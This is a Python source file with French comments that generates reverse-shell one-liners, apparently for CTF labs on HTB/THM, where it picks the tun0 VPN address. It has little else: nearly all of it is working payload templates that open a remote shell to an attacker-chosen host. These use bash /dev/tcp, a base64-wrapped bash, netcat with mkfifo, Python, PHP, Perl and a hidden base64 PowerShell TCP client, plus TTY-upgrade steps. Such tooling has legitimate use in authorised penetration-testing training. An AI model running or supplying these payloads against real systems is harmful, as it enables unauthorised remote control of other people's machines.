"""Générateur de reverse shells et petites aides réseau."""

from __future__ import annotations

import base64
import ipaddress
import re
import socket
import subprocess


def detect_lhost() -> str:
    """IP de tun0 (VPN HTB/THM) en priorité, sinon la première IP non locale."""
    try:
        out = subprocess.run(["ip", "-o", "-4", "addr", "show"], capture_output=True,
                             text=True, timeout=2, encoding="utf-8", errors="replace").stdout
    except (OSError, subprocess.TimeoutExpired):
        out = ""
    addrs = re.findall(r"^\d+:\s+(\S+)\s+inet\s+([\d.]+)", out, re.M)
    for iface, ip in addrs:
        if iface.startswith("tun"):
            return ip
    for iface, ip in addrs:
        if not ipaddress.ip_address(ip).is_loopback:
            return ip
    # Repli sans la commande `ip` : IP source de la route par défaut (aucun paquet envoyé)
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect(("10.255.255.255", 1))
            return s.getsockname()[0]
    except OSError:
        return ""


def build_shells(lhost: str, lport: int) -> list[dict]:
    ipaddress.ip_address(lhost)           # refuse tout ce qui n'est pas une IP
    lport = int(lport)
    if not 0 < lport < 65536:
        raise ValueError("Port invalide")

    bash = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    ps = (
        f"$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();"
        "[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
        "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);"
        "$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);"
        "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
    )
    ps_b64 = base64.b64encode(ps.encode("utf-16le")).decode()
    bash_b64 = base64.b64encode(bash.encode()).decode()

    return [
        {"name": "Bash", "os": "linux", "cmd": bash},
        {"name": "Bash (base64, évite les caractères spéciaux)", "os": "linux",
         "cmd": f"echo {bash_b64} | base64 -d | bash"},
        {"name": "Netcat mkfifo", "os": "linux",
         "cmd": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {lhost} {lport} >/tmp/f"},
        {"name": "Python3", "os": "linux",
         "cmd": f"python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{lhost}\",{lport}));"
                "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/bash\")'"},
        {"name": "PHP", "os": "linux",
         "cmd": f"php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"sh <&3 >&3 2>&3\");'"},
        {"name": "Perl", "os": "linux",
         "cmd": f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
                "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                "open(STDERR,\">&S\");exec(\"sh -i\");};'"},
        {"name": "PowerShell (base64)", "os": "windows", "cmd": f"powershell -nop -w hidden -e {ps_b64}"},
        {"name": "Upgrade TTY", "os": "linux",
         "cmd": "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'  # puis Ctrl+Z, "
                "stty raw -echo; fg, export TERM=xterm"},
    ]
